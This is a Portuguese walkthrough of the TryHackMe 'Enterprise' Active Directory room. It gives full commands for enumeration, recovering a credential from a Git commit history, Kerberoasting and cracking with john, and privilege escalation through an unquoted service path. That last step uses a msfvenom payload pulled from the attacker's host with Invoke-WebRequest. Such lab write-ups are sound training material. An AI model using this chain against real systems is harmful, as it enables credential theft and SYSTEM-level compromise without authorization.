# Enterprise

[Sala na TryHackMe](https://tryhackme.com/room/enterprise) · Challenge · Hard · Active Directory e serviço Windows

## Tarefa 1 - Get Connected!

### Pergunta 1 - Arquivo de configuração VPN

Abra a página **Access** do TryHackMe e baixe a configuração da região escolhida.

Resposta: sem resposta; clicar **Check**.

### Pergunta 2 - Cliente OpenVPN

Conecte o cliente OpenVPN com o arquivo baixado. A linha `Initialization Sequence Completed` confirma a conexão.

Resposta: sem resposta; clicar **Check**.

### Pergunta 3 - Verificação da conexão

Atualize **Access** e confira o estado conectado e o IP interno.

Resposta: sem resposta; clicar **Check**.

### Pergunta 4 - Máquina de ataque no navegador

A AttackBox é uma alternativa à VPN local. A pergunta é apenas uma confirmação de leitura: use a sua Kali conectada à VPN quando ela alcançar a rede do laboratório.

Resposta: sem resposta; clicar **Check**.

### Pergunta 5 - Início da Lab Machine

Inicie a máquina da sala, anote o IP atual e espere as portas responderem antes da enumeração.

Resposta: sem resposta; clicar **Check**.

## Preparação para a Tarefa 2

Substitua `ALVO` pelo IP mostrado na sala. Confirme o controlador de domínio e os serviços relevantes:

```bash
nmap -Pn -sT -sV -p 80,88,389,445,3389,5985,7990 ALVO
smbclient -L //ALVO -N -m SMB3
```

O host usa o domínio `LAB.ENTERPRISE.THM`. A página da porta `7990` traz um aviso de migração da empresa para o GitHub. Siga essa pista até a [organização Enterprise-THM](https://github.com/Enterprise-THM), abra a lista de membros, o repositório `mgmtScript.ps1` de Nik e o histórico de `SystemInfo.ps1`. A comparação entre os dois commits revela uma credencial removida da versão atual. Anote-a localmente como `SENHA_NIK`.

```bash
git clone https://github.com/Nik-enterprise-dev/mgmtScript.ps1.git
git -C mgmtScript.ps1 log --oneline --all
git -C mgmtScript.ps1 log --all -p -- SystemInfo.ps1
netexec smb ALVO -u nik -p 'SENHA_NIK' -d LAB.ENTERPRISE.THM
```

Acesso anônimo ao compartilhamento `Users` revela diretórios de usuários, mas a credencial do histórico de PowerShell em `LAB-ADMIN` é uma pista sem acesso útil nesta cadeia. A credencial obtida do commit permite pedir um ticket do SPN `HTTP/LAB-DC` associado à conta `bitbucket`. Salve e quebre o hash em ambiente local; não coloque a senha recuperada no guia.

```bash
impacket-GetUserSPNs 'LAB.ENTERPRISE.THM/nik:SENHA_NIK' -dc-ip ALVO \
  -request -outputfile bitbucket.tgs
gzip -dc /usr/share/wordlists/rockyou.txt.gz > /tmp/rockyou-enterprise.txt
john --wordlist=/tmp/rockyou-enterprise.txt bitbucket.tgs
john --show bitbucket.tgs
```

Use o valor descoberto como `SENHA_BITBUCKET` nos passos seguintes. Se a distribuição já trouxer `rockyou.txt` descompactado, utilize-o diretamente.

## Tarefa 2 - Flag Submission Panel

### Pergunta 1 - Conteúdo de User.txt

Valide a conta `bitbucket` no SMB e leia seu desktop no compartilhamento `Users`. O comando `get` baixa somente o arquivo da flag para o diretório atual; confira o conteúdo e envie-o no campo **User.txt**.

```bash
netexec smb ALVO -u bitbucket -p 'SENHA_BITBUCKET' -d LAB.ENTERPRISE.THM
smbclient //ALVO/Users -U 'LAB.ENTERPRISE.THM/bitbucket%SENHA_BITBUCKET' \
  -c 'cd bitbucket/Desktop; get user.txt'
cat user.txt
```

Resposta: `THM{ed8...}`

### Pergunta 2 - Conteúdo de Root.txt

A conta `bitbucket` possui acesso RDP. Entre no desktop, abra PowerShell e examine a configuração e a ACL do serviço ZeroTier. Confirme na sua instância que ele roda como `LocalSystem`, que o caminho do executável contém espaços **sem aspas** e que a pasta onde será criado `Zero.exe` permite escrita ao usuário.

```powershell
sc.exe qc zerotieroneservice
(Get-Acl 'C:\Program Files (x86)\Zero Tier').Access |
  Format-Table IdentityReference,FileSystemRights
```

No caminho vulnerável, o Windows tenta `Zero.exe` na pasta gravável antes do executável verdadeiro. Crie um executável de laboratório que copie a flag para o desktop acessível pelo compartilhamento SMB. A máquina de ataque pode gerar e servir o arquivo; use seu IP de VPN em `ATACANTE`.

```bash
msfvenom -p windows/x64/exec \
  CMD='powershell -NoProfile -Command Copy-Item C:/Users/Administrator/Desktop/root.txt C:/Users/bitbucket/Desktop/root-copy.txt' \
  -f exe -o Zero.exe
python3 -m http.server 8000
```

No RDP, transfira o arquivo para a pasta **exatamente identificada** na configuração do serviço e reinicie-o. O erro 1053 pode aparecer se `Zero.exe` não implementar o protocolo de serviço; verifique o efeito antes de concluir que falhou.

```powershell
Invoke-WebRequest http://ATACANTE:8000/Zero.exe \
  -OutFile 'C:\Program Files (x86)\Zero Tier\Zero.exe'
Get-Item 'C:\Program Files (x86)\Zero Tier\Zero.exe'
sc.exe stop zerotieroneservice
sc.exe start zerotieroneservice
```

Volte ao SMB para ler a cópia, envie seu conteúdo no campo **Root.txt** e remova o executável criado no laboratório. Encerre a Lab Machine ao concluir.

```bash
smbclient //ALVO/Users -U 'LAB.ENTERPRISE.THM/bitbucket%SENHA_BITBUCKET' \
  -c 'cd bitbucket/Desktop; get root-copy.txt'
cat root-copy.txt
```

Resposta: `THM{1a1...}`

## Arquivos auxiliares

Este guia não requer arquivos auxiliares permanentes. O executável e os tickets acima são criados somente durante a resolução e devem ser descartados ao final.
